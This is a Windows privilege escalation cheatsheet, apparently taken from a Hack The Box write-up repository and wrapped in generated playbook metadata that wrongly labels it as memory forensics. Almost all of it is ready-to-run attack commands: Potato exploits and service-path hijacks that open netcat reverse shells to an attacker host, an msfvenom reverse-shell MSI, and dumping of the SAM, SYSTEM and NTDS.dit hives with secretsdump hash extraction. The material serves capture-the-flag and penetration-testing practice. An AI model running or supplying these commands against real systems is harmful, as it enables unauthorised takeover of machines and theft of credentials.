# Windows Privilege Escalation Cheatsheet

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-148C5856CEA030C8`
> Repository: momenbasel/htb-writeups
> Original path: resources/cheatsheets/privesc-windows.md
> Source: https://github.com/momenbasel/htb-writeups/blob/a3a1efa73e3a935bc423941ac622fde48475b6c6/resources/cheatsheets/privesc-windows.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `memory_forensics`
**Platform:** Hack The Box
**Difficulty:** 

## Description

Public hack the box write-up for Windows Privilege Escalation Cheatsheet.

## Concept

Public hack the box write-up for Windows Privilege Escalation Cheatsheet.

## Objective

Reproduce the documented solution for Windows Privilege Escalation Cheatsheet and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

netcat, file, impacket

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
# 1. Check privileges
whoami /priv
# SeImpersonatePrivilege -> Potato attacks
# SeBackupPrivilege -> Read any file (SAM/SYSTEM)
# SeRestorePrivilege -> Write any file
# SeTakeOwnershipPrivilege -> Take ownership of any object

# 2. Stored credentials
cmdkey /list
runas /savecred /user:administrator cmd.exe

# 3. AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
# If both = 1: msiexec /quiet /qn /i shell.msi

# 4. AutoLogon credentials
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\Currentversion\Winlogon"

# 5. Unattend files
dir /s /b C:\unattend.xml C:\sysprep.xml C:\sysprep.inf 2>nul
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
# Requires: SeImpersonatePrivilege or SeAssignPrimaryTokenPrivilege

# PrintSpoofer (Windows 10 / Server 2016-2019)
.\PrintSpoofer64.exe -c "cmd /c whoami > C:\temp\output.txt"
.\PrintSpoofer64.exe -i -c powershell.exe

# GodPotato (Windows 8 - 11, Server 2012 - 2022)
.\GodPotato.exe -cmd "cmd /c whoami"
.\GodPotato.exe -cmd "C:\temp\nc.exe 10.10.14.X 4444 -e cmd.exe"

# JuicyPotatoNG
.\JuicyPotatoNG.exe -t * -p "C:\temp\nc.exe" -a "10.10.14.X 4444 -e cmd.exe"

# SweetPotato
.\SweetPotato.exe -p C:\temp\nc.exe -a "10.10.14.X 4444 -e cmd.exe"

# RoguePotato
.\RoguePotato.exe -r 10.10.14.X -e "cmd.exe /c C:\temp\nc.exe 10.10.14.X 4444 -e cmd.exe" -l 9999
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
# Unquoted service paths
wmic service get name,displayname,pathname,startmode | findstr /i /v "C:\Windows\\" | findstr /i /v """

# Weak service permissions
accesschk.exe -uwcqv "Everyone" * /accepteula
accesschk.exe -uwcqv "Users" * /accepteula

# Modify service binary path
sc config VulnService binpath= "C:\temp\nc.exe 10.10.14.X 4444 -e cmd.exe"
sc stop VulnService
sc start VulnService

# Writable service binary
# Replace the binary with your payload
copy C:\temp\shell.exe "C:\Program Files\VulnService\service.exe"
sc stop VulnService
sc start VulnService

# DLL hijacking
# Find missing DLLs with Process Monitor
# Place malicious DLL in writable directory in service PATH
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```bash
# Writable service registry keys
# Check HKLM\System\CurrentControlSet\Services\
reg query HKLM\System\CurrentControlSet\Services\VulnService
# If writable, change ImagePath

# AutoRun programs
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run
reg query HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run
# If writable location, replace binary with payload

# AlwaysInstallElevated
msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.14.X LPORT=4444 -f msi -o shell.msi
msiexec /quiet /qn /i C:\temp\shell.msi
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```bash
# Method 1: Copy SAM and SYSTEM
reg save HKLM\SAM C:\temp\SAM
reg save HKLM\SYSTEM C:\temp\SYSTEM

# Method 2: Using robocopy
robocopy /b C:\Users\Administrator\Desktop C:\temp flag.txt

# Method 3: diskshadow + robocopy for NTDS.dit
# Create shadow copy script:
set context persistent nowriters
add volume c: alias mydrive
create
expose %mydrive% z:
# Run: diskshadow /s script.txt
robocopy /b z:\Windows\NTDS C:\temp NTDS.dit

# Extract hashes
impacket-secretsdump -sam SAM -system SYSTEM LOCAL
impacket-secretsdump -ntds NTDS.dit -system SYSTEM LOCAL
```

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

```bash
# List scheduled tasks
schtasks /query /fo LIST /v

# Check for writable task binaries
icacls "C:\Path\To\Task\Binary.exe"

# Check for tasks running as SYSTEM
schtasks /query /fo LIST /v | findstr /i "Run As User" | findstr /i "SYSTEM"
```

## Source

- Repository: `momenbasel/htb-writeups`
- Path: `resources/cheatsheets/privesc-windows.md`
- Commit: `a3a1efa73e3a935bc423941ac622fde48475b6c6`
- URL: https://github.com/momenbasel/htb-writeups/blob/a3a1efa73e3a935bc423941ac622fde48475b6c6/resources/cheatsheets/privesc-windows.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
